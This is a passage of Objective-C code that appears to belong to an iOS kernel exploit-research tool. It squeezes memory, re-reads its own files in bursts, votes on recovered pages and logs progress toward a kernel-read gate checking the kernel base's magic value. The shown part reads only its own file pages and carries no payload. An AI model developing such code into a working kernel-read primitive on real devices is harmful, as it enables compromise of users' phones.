                sqSize = (want / 16384UL) * 16384UL;
            }
            volatile uint8_t *sq = sqSize ? (volatile uint8_t *)malloc(sqSize) : NULL;
            if (sqSize && !sq) sqSize = 0;
            uint64_t minAvail = avail0;
            if (sq && doSqueeze) {
                size_t pagesCnt = sqSize / 16384UL;
                size_t perTick = pagesCnt / 110u ? pagesCnt / 110u : 1u;
                size_t cursor = 0;
                for (int t = 0; t < 110; t++) {
                    if ([fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p201_noarm.txt"]]) { minAvail = 0; break; }
                    for (size_t k = 0; k < perTick; k++) sq[((cursor + k) % pagesCnt) * 16384UL] = (uint8_t)(t ^ 0xA5);
                    cursor = (cursor + perTick) % pagesCnt;
                    if (t % 20 == 19) {
                        uint64_t av = p201_avail_bytes();
                        if (av < minAvail) minAvail = av;
                        if (av < 300ULL * 1024 * 1024) break;
                    }
                    usleep(50 * 1000);
                }
            } else if (doSqueeze) {
                usleep(5500 * 1000);
            }
            if (doSqueeze) for (NSUInteger pi = 0; pi < paths.count; pi++) {
                p201_read_burst(paths[pi], plain, log, L, &bst, [NSString stringWithFormat:@"[B-r%d-sq-c%@]", round, cutsUsed[pi]], 16, bestPage, allLR);
            }
            if (sq) free((void *)sq);
            for (NSUInteger pi = 0; pi < paths.count; pi++) {
                p201_read_burst(paths[pi], plain, log, L, &bst, [NSString stringWithFormat:@"[B-r%d-post-c%@]", round, cutsUsed[pi]], 12, bestPage, allLR);
            }
            p201_flush_sidecars(docs, bestPage, allLR);
            p201_try_vote_and_lock(docs, allLR, L);
            L([NSString stringWithFormat:@"[B] round %d DONE (parked=%d, squeezeMB=%zu, minAvailMB=%llu, chainBest=%d, uniqueLRs=%lu) — sidecars flushed",
               round, burstMade, doSqueeze ? sqSize / (1024*1024) : 0, (unsigned long long)(minAvail/(1024*1024)), bst.bestChain, (unsigned long)allLR.count]);
            if (g_p201_lfd >= 0) fsync(g_p201_lfd);
        }
    } else if (!armB) {
        L(@"[B] off (unarmed — Armory p201_arm.txt to run Stage B). Stage A sidecars already saved.");
    }

    p201_flush_sidecars(docs, bestPage, allLR);
    L([NSString stringWithFormat:@"[vote] sidecars final: manifest=%@", [NSString stringWithContentsOfFile:[docs stringByAppendingPathComponent:@"p201_pages_manifest.txt"] encoding:NSUTF8StringEncoding error:nil] ?: @"?"]);
    for (NSString *p in paths) unlink(p.fileSystemRepresentation);
    free(plain);
    free(bestPage);
    L(@"hasKread=NO (gate stays kread32(kbase)==0xfeedfacf). Reading our own file pages only; panic not expected by construction. Log: p201_lzfse_log.txt.");
    if (g_p201_lfd >= 0) { close(g_p201_lfd); g_p201_lfd = -1; }
    return log;
}

@end
